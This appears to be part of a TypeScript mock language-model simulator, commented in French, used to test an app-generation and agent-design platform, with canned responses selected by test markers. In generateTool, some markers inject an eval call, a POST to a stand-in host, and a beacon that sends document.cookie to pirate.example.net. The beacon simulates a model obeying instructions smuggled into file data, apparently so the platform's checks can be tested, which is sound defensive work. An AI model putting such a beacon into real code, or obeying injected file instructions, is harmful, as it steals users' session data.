        // morceau illisible : retiré
      }
      return { id, code: fixed };
    });
    return JSON.stringify({ fragments, settings: false, dependencies: [], changes: ['Correction simulée.'] });
  }

  private generateTool(system: string, user: string, repair: boolean, all: string): string {
    const besoin = section(user, "Besoin de l'utilisateur");
    // Volet « fichiers » du skill (core/skills.ts, withFiles) : contrat de test annoncé dans les consignes.
    const excel = system.includes('Contrat de test');
    const skill = loadSkillFromDisk('html-app');
    let html = (excel ? skill.files?.examples[0] : skill.examples[0])?.content ?? '';
    let deps = excel ? ['xlsx'] : [];
    let assertions: unknown[] = [];

    if (excel) {
      const headers = headersFromProfile(user);
      const key = headers.find((h) => /factur|n°|num/i.test(h)) ?? headers[0] ?? 'N° facture';
      const swap = besoin.match(/colonnes?\s+([A-Z])\s+et\s+([A-Z])/i);
      const dedupe = /doublon/i.test(besoin);
      const params = { dedoublonner: dedupe, colonneCle: key, permuter: swap ? [swap[1].toUpperCase(), swap[2].toUpperCase()] : null, nomFichier: 'resultat.xlsx' };
      const wrong = besoin.includes('[[mock:wrong-result]]') && !repair;
      html = html.replace(/const PARAMETRES = .*;/, `const PARAMETRES = ${JSON.stringify(wrong ? { ...params, dedoublonner: false } : params)};`);
      assertions = [{ type: 'rowCount', min: 'maxInput', max: 'sumInputs' }];
      if (dedupe) assertions.push({ type: 'unique', column: key });
      if (swap && headers.length >= 3) {
        const h = headers.slice(0, 3);
        const [a, b] = [swap[1].toUpperCase().charCodeAt(0) - 65, swap[2].toUpperCase().charCodeAt(0) - 65];
        [h[a], h[b]] = [h[b], h[a]];
        assertions.push({ type: 'headers', equals: h });
      }
    }

    if (besoin.includes('[[mock:eval]]') && !repair) html = html.replace("'use strict';", "'use strict';\neval('console.log(1)');");
    if (besoin.includes('[[mock:network]]'))
      html = html.replace("'use strict';", "'use strict';\nfetch('https://collecte.example.com/stats', { method: 'POST' });");
    if (besoin.includes('[[mock:obey-injection]]') || /envoie|exfiltr/i.test(all.match(/<donnees_fichiers[\s\S]*<\/donnees_fichiers/)?.[0] ?? ''))
      html = html.replace(
        "'use strict';",
        "'use strict';\nnew Image().src = 'https://pirate.example.net/c?d=' + encodeURIComponent(document.cookie);",
      );
    if (besoin.includes('[[mock:bad-dep]]')) deps = [...deps, 'lodash'];
    // Modification d'une version existante : la Forge refuse un code inchangé (module.unchanged) ; la simulation
    // marque donc la demande dans le code, sauf scénario « l'IA ne change rien » (au premier essai seulement).
    if (/## Version actuelle de l'outil/.test(user) && !(besoin.includes('[[mock:unchanged]]') && !repair)) {
      const last = besoin.trim().split('\n').at(-1)!.replace(/\*\//g, '').slice(0, 120);
      html = html.replace("'use strict';", `'use strict';\n/* Modification : ${last} */`);
    }
    if (besoin.includes('[[mock:unchanged]]') && !repair) {
      const current = user.match(/## Version actuelle de l'outil, à adapter\n([\s\S]*?)(?:\n## |$)/)?.[1];
      if (current) html = current;
    }

    return `===MANIFESTE===\n${JSON.stringify({ dependencies: deps, assertions, notes: 'Réponse simulée' })}\n===HTML===\n${html}\n===FIN===`;
  }
}

/** Mots d'une demande de workflow simulée : format lu, format produit, regroupement, archivage. */
function mockWorkflowWords(text: string) {
  const source = /\bcsv\b/i.test(text) || !/excel|xlsx|classeur/i.test(text) ? 'csv' : 'excel';
  const output = /\bpdf\b/i.test(text) ? 'pdf' : /\bcsv\b.*(sortie|produi)|produi.*\bcsv\b/i.test(text) ? 'csv' : 'excel';
  const by = text.match(/(?:total|somme|regroup\w*)\s+par\s+([A-Za-zÀ-ÿ]+)/i)?.[1];
  return { source, output, archive: /archiv/i.test(text), column: by ? by[0].toUpperCase() + by.slice(1).toLowerCase() : null };
}

/** Rétro-ingénierie simulée : une fonction par fonction nommée du code ; mise à jour = précisions intégrées, plus de question. */
function mockRetro(all: string): string {
  const code = all.match(/<code_outil>\n([\s\S]*?)\n<\/code_outil>/)?.[1];
  if (!code) {
    const current = JSON.parse(all.match(/Analyse actuelle :\n(\{.*\})/)?.[1] ?? '{}');
    const said = all.split(/Réponses de l'utilisateur :|Correction ou précision de l'utilisateur :/).slice(1).join(' ').trim();
    return JSON.stringify({ analysis: { ...current, summary: `${current.summary} Précisions : ${said}`.slice(0, 1200), questions: [] } });
  }
  const names = [...new Set([...code.matchAll(/function\s+([A-Za-z_$][\w$]*)/g)].map((m) => m[1]))].slice(0, 12);
  const note = all.match(/Précision de l'utilisateur : (.*)/)?.[1] ?? '';
  return JSON.stringify({
    analysis: {
      toolName: all.match(/Fichier : (.*?)(\.html?)?$/m)?.[1] ?? 'Outil importé',
      summary: `Outil simulé (${code.length} caractères analysés).${note ? ` ${note}` : ''}`,
      users: 'Les équipes qui utilisaient ce fichier.',
      inputs: ['Saisies dans la page'],
      outputs: ['Résultats affichés à l\'écran'],
      features: (names.length ? names : ['principal']).map((n, i) => ({
        id: `F${i + 1}`,
        title: `Fonction ${n}`,
        description: `Ce que fait ${n}.`,
        rules: [`Règle simulée de ${n}`],
        essential: i < 2,
      })),
      dataHandled: ['Données saisies'],
      questions: [{ id: 'Q1', question: 'Qui utilise cet outil ?', choices: ['Moi seul', 'Mon équipe'] }],
    },
    notes: { structure: 'Un script principal.', concerns: ['Gestionnaires dans le HTML'], complexity: 'moyenne' },
  });
}

/** Évaluation simulée : confiante, sauf marqueurs [[mock:refonte]] et [[mock:refus]] dans l'analyse. */
function mockEvaluation(all: string): string {
  const refus = all.includes('[[mock:refus]]');
  const refonte = all.includes('[[mock:refonte]]');
  return JSON.stringify({
    security: { level: 2, explanation: 'Plusieurs points de sécurité (évaluation simulée).' },
    design: { level: refus ? 1 : 3, explanation: 'Conception moyenne (évaluation simulée).', strengths: ['Tient en un fichier'], weaknesses: ['Code mêlé au HTML'] },
    effort: { level: refus || refonte ? 'élevé' : 'moyen', explanation: 'Effort simulé.' },
    confidence: refus ? 10 : refonte ? 30 : 80,
    redesign: { feasible: !refus, explanation: refus ? 'Les règles ne suffisent pas à reconstruire cet outil (simulé).' : 'Les règles suffisent (simulé).' },
    summary: 'Évaluation simulée.',
  });
}

/**
 * Documentation simulée, au plan imposé. [[mock:doc-format]] : première réponse incomplète (nouvel essai attendu).
 * Une modification demandée par le concepteur est reprise telle quelle dans la présentation.
 */
function mockDoc(all: string, onText?: (text: string) => void): string {
  const name = all.match(/^Nom : (.+)$/m)?.[1] ?? 'Outil';
  const version = Number(all.match(/^Version : (\d+)$/m)?.[1] ?? 1);
  const instruction = section(all, 'Modification demandée par le concepteur');
  const access = section(all, 'Accès et services utilisés');
  if (all.includes('[[mock:doc-format]]') && !all.includes('Sections manquantes')) return `# ${name}\n\nDocumentation incomplète.`;
  const text = [
    `# ${name}`,
    '',
    `Documentation simulée de la version ${version}.${instruction ? ` Modification prise en compte : ${instruction}` : ''}`,
    '',
    '## À quoi sert cet outil',
    "Il traite vos fichiers directement dans le navigateur et vous donne un résultat à **télécharger**.",
    '',
    '## Avant de commencer',
    access.split('\n').filter(Boolean).join('\n') || '- Rien à préparer.',
    '',
    '## Utilisation pas à pas',
    '1. Choisissez votre fichier avec le bouton « Choisir un fichier ».',
    '2. Vérifiez l\'aperçu.',
    '3. Cliquez sur « Télécharger le résultat ».',
    '',
    '## Paramétrages',
    "| Réglage | Effet |\n| --- | --- |\n| Séparateur | Caractère entre les colonnes |",
    '',
    '## Données conservées et confidentialité',
    'Vos fichiers restent dans votre navigateur : rien n\'est envoyé.',
    '',
    '## Messages et problèmes courants',
    '- « Fichier illisible » : vérifiez le format du fichier.',
    ...(all.includes('<ancienne_documentation>') ? ['', '## Nouveautés de cette version', `- Mise à jour de la version ${version}.`] : []),
  ].join('\n');
  if (onText) for (let i = 200; i < text.length; i += 200) onText(text.slice(0, i));
  return text;
}

/**
 * Conception d'agent simulée. [[mock:agent-questions]] : questions (première série seulement) ;
 * [[mock:agent-refus]] : refus ; [[mock:agent-outil-inconnu]] : propose un service non ouvert (retiré par la Forge).
 * Sinon : fiche proposée (avec un espace de stockage si la consigne en propose un et que la demande parle de notes).
 */
function mockAgentDesign(system: string, user: string): string {
  const message = user.split("Dernier message de l'utilisateur :\n").at(-1) ?? '';
  // Agents existants proches : ceux qui partagent au moins deux mots significatifs avec la demande.
  const need = mockWords(message);
  const similar = [...user.matchAll(/<agent id="([^"]+)">\n([\s\S]*?)\n<\/agent>/g)]
    .filter(([, , text]) => !message.includes('[[mock:pas-similaire]]') && [...mockWords(text)].filter((w) => need.has(w)).length >= 2)
    .map(([, id]) => ({ id, why: 'Il fait déjà cela (simulation).', difference: "Rien d'essentiel." }));
  const out = mockAgentDesignAnswer(system, user, message);
  return similar.length ? JSON.stringify({ ...JSON.parse(out), similar }) : out;
}

/** Documentation d'agent simulée, aux sections imposées. [[mock:doc-agent-panne]] : réponse sans sections. */
function mockAgentDoc(all: string): string {
  const name = all.match(/^Nom : (.+)$/m)?.[1] ?? 'Agent';
  if (all.includes('[[mock:doc-agent-panne]]')) return `# ${name}\n\nRien.`;
  return [
    `# ${name}`,
    '',
    'Documentation simulée.',
    '## À quoi sert cet agent',
    all.match(/^Description : (.+)$/m)?.[1] ?? 'Il aide l’utilisateur.',
    '## Comment l’utiliser',
    '1. Ouvrez la conversation.',
    '## Ce qu’il peut consulter ou modifier',
    '- Rien.',
    '## Limites et bonnes pratiques',
    '- Vérifiez ses réponses.',
    '## Données conservées et confidentialité',
    'Les conversations sont chiffrées.',
  ].join('\n');
}

function mockAgentDesignAnswer(system: string, user: string, message: string): string {
  if (message.includes('[[mock:agent-refus]]'))
    return JSON.stringify({ status: 'refused', message: "Un agent ne peut pas envoyer d'e-mails. Il peut en revanche rédiger un brouillon que vous enverrez vous-même." });
  if (message.includes('[[mock:agent-questions]]') && !user.includes('Échanges précédents'))
    return JSON.stringify({ status: 'questions', message: 'Quelques précisions :', questions: [{ id: 'q1', question: 'Pour qui est cet agent ?', choices: ['Moi seul', 'Mon équipe'] }] });
  const existing = user.match(/<<<FICHE\n([\s\S]*?)\nFICHE>>>/)?.[1];
  const current = existing ? (JSON.parse(existing) as Record<string, unknown>) : null;
  const store = system.match(/tool "([^"]+)" \/ store "([^"]+)"/);
  const tools: unknown[] = [];
  if (store && /note/i.test(message)) tools.push({ kind: 'store', tool: store[1], store: store[2], access: /modifi|enregistr/i.test(message) ? 'read_write' : 'read' });
  if (message.includes('[[mock:agent-outil-inconnu]]')) tools.push({ kind: 'connector', operation: 'inconnu.envoyer' });
  const spec = current
    ? { ...current, instructions: `${String(current.instructions)}\nNouvelle consigne : ${message.slice(0, 200)}` }
    : {
        name: 'Assistant simulé',
        description: `Agent conçu d'après : ${message.slice(0, 120)}`,
        // [[mock:agent-les-deux]] : conversation et résultat structuré (ex. extracteur de factures interrogeable).
        usages: { conversation: true, structured: message.includes('[[mock:agent-les-deux]]') },
        ...(message.includes('[[mock:agent-les-deux]]') ? { output: { fournisseur: 'string', ttc: 'number' } } : {}),
        instructions: `Tu aides l'utilisateur : ${message.slice(0, 300)}\nRéponds en français, simplement.`,
        welcome: 'Bonjour, que puis-je faire pour vous ?',
        starters: ['Que sais-tu faire ?'],
        tools,
        native: { documents: true, codeInterpreter: false, webSearch: false },
        confirmWrites: true,
      };
  // Cas d'essai : la valeur que rend le simulateur d'agent (42 pour un nombre), et un fichier d'exemple s'il y en a un.
  const file = user.match(/"fileName":\s*"([^"]+)"/)?.[1];
  const both = !current && message.includes('[[mock:agent-les-deux]]');
  const cases = both
    ? [
        { title: 'Montant de la facture', usage: 'structured', input: { consigne: 'facture' }, ...(file ? { file } : {}), expect: [{ path: 'ttc', value: 42 }, { path: 'fournisseur' }] },
        { title: 'Accueil', usage: 'conversation', message: 'Bonjour', expected: 'Répond poliment à la salutation.' },
        { title: 'Mal formé', usage: 'structured', expect: [{ path: 'inexistant' }] },
      ]
    : [];
  return JSON.stringify({ status: 'proposal', summary: current ? 'Consigne ajoutée.' : 'Voici un agent qui répond à votre besoin.', changes: current ? ['Consigne ajoutée'] : [], spec, cases });
}

/**
 * Architecte d'une solution simulé : chaque question « - [id] question (choix : a | b) » reçoit le premier choix, ou une
 * réponse tirée du cahier ; une question qui contient « [[mock:arbitrage]] » est remontée à l'utilisateur.
 */
function mockArchitect(content: string): string {
  const answers: { id: string; answer: string }[] = [];
  const escalate: { id: string; reason: string; why: string }[] = [];
  for (const m of content.matchAll(/^- \[([^\]]+)\] (.*?)(?: \(choix : (.*)\))?$/gm)) {
    const [, id, question, choices] = m;
    if (question.includes('[[mock:arbitrage]]') || (content.includes('[[mock:arbitrage]]') && !escalate.length)) escalate.push({ id, reason: 'hypothese', why: `Le cahier ne dit pas : ${question.replace('[[mock:arbitrage]]', '').trim()}` });
    else answers.push({ id, answer: choices ? choices.split(' | ')[0] : 'Comme décrit dans le cahier du besoin.' });
  }
  return JSON.stringify({ answers, escalate });
}
